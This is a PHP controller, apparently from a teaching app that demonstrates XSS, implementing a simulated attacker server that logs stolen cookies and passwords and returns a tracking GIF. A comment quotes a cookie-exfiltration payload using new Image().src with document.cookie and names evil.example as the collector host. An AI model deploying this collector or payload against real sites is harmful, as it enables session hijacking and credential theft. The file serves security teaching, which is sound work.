<?php

namespace App\Controllers;

use App\Models\StolenData;
use App\Responses\HtmlResponse;
use Framework\Core\BaseController;
use Framework\Http\Request;
use Framework\Http\Responses\Response;

/**
 * Simulovaný server útočníka – prijíma ukradnuté dáta (cookies, heslá) z XSS útokov.
 * V skutočnosti by bežal na inej doméne, napr. https://evil.example/steal.php.
 */
class AttackerController extends BaseController
{
    public function authorize(Request $request, string $action): bool
    {
        return true;
    }

    public function index(Request $request): Response
    {
        return $this->html(['items' => StolenData::getAll(orderBy: 'id DESC')]);
    }

    /**
     * Prijme dáta (volá ho napr. new Image().src='...&data=' + document.cookie) a vráti 1×1 GIF.
     */
    public function steal(Request $request): Response
    {
        $data = (string)($request->value('data') ?? '');
        if ($data !== '') {
            StolenData::record($data, $request->server('HTTP_REFERER'), $request->server('HTTP_USER_AGENT'));
        }
        header('Access-Control-Allow-Origin: *');
        return new HtmlResponse(base64_decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'), 'image/gif');
    }

    public function clear(Request $request): Response
    {
        if ($request->isPost()) {
            foreach (StolenData::getAll() as $item) {
                $item->delete();
            }
        }
        return $this->redirect($this->url('attacker.index'));
    }
}
